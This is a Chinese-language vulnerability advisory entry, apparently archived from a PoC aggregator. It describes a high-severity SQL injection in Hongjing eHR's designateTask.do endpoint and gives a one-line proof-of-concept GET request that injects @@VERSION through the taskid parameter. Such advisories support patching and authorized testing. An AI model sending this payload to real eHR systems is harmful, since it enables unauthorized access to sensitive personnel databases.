---
title: 宏景eHR /performance/objectiveManage/designateTask.do SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 宏景
product: 宏景eHR
published: '2026-04-17'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/fVsrQwdgd2MzDcNKmwxO2v6GQ9_SzGCXDB5Hef-PMMVbPHiXVjF8qIxDfs6heIpWDClm1QhcemIXuK_lLU_U2REiH8ABxB0ZUatRx4d05VNXxyLAcjuEsARMYDv1FCnTbypP
references:
- https://ddpoc.com/DVB-2026-11134.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AE%8F%E6%99%AFOA/%E5%AE%8F%E6%99%AFeHR%E4%BA%BA%E5%8A%9B%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3loadtree%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/techblog/detail/89
- https://www.cnblogs.com/pursue-security/p/17704093.html
- https://www.secrss.com/articles/54590
- https://cn-sec.com/archives/2610401.html
- https://avd.aliyun.com/detail?id=AVD-2025-1793842
- https://blog.csdn.net/qq_36618918/article/details/135557652
- https://cn-sec.com/archives/1730005.html
- https://cn-sec.com/archives/4097242.html
---

# 宏景eHR /performance/objectiveManage/designateTask.do SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fVsrQwdgd2MzDcNKmwxO2v6GQ9_SzGCXDB5Hef-PMMVbPHiXVjF8qIxDfs6heIpWDClm1QhcemIXuK_lLU_U2REiH8ABxB0ZUatRx4d05VNXxyLAcjuEsARMYDv1FCnTbypP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：宏景eHR
- **收录日期**：2026-04-17
- **PoC 状态**：Public

## 描述

宏景eHR是由北京宏景世纪软件有限公司推出的一体化人力资源管理平台，涵盖组织管理、人事管理、薪酬管理、绩效管理、招聘管理、培训管理、考勤管理等核心功能模块，广泛应用于政府机关、企事业单位、医院、学校等组织中。该系统采用Java EE架构，支持多组织、多账簿、多币种的复杂业务场景，提供Web管理平台和移动端应用。宏景eHR的 /performance/objectiveManage/designateTask.do 接口存在SQL注入漏洞，攻击者可通过 taskid 参数构造恶意SQL语句，获取数据库敏感信息。

## PoC

```http
GET /performance/objectiveManage/designateTask.do?b_save&taskid=@@VERSION HTTP/1.1
```

独立文件：[`pocs/2026/2026_宏景ehr-performance-objectivemanage-designatetask-do-sql-注入漏洞.http`](../../pocs/2026/2026_宏景ehr-performance-objectivemanage-designatetask-do-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://ddpoc.com/DVB-2026-11134.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AE%8F%E6%99%AFOA/%E5%AE%8F%E6%99%AFeHR%E4%BA%BA%E5%8A%9B%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3loadtree%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/techblog/detail/89
- https://www.cnblogs.com/pursue-security/p/17704093.html
- https://www.secrss.com/articles/54590
- https://cn-sec.com/archives/2610401.html
- https://avd.aliyun.com/detail?id=AVD-2025-1793842
- https://blog.csdn.net/qq_36618918/article/details/135557652
- https://cn-sec.com/archives/1730005.html
- https://cn-sec.com/archives/4097242.html
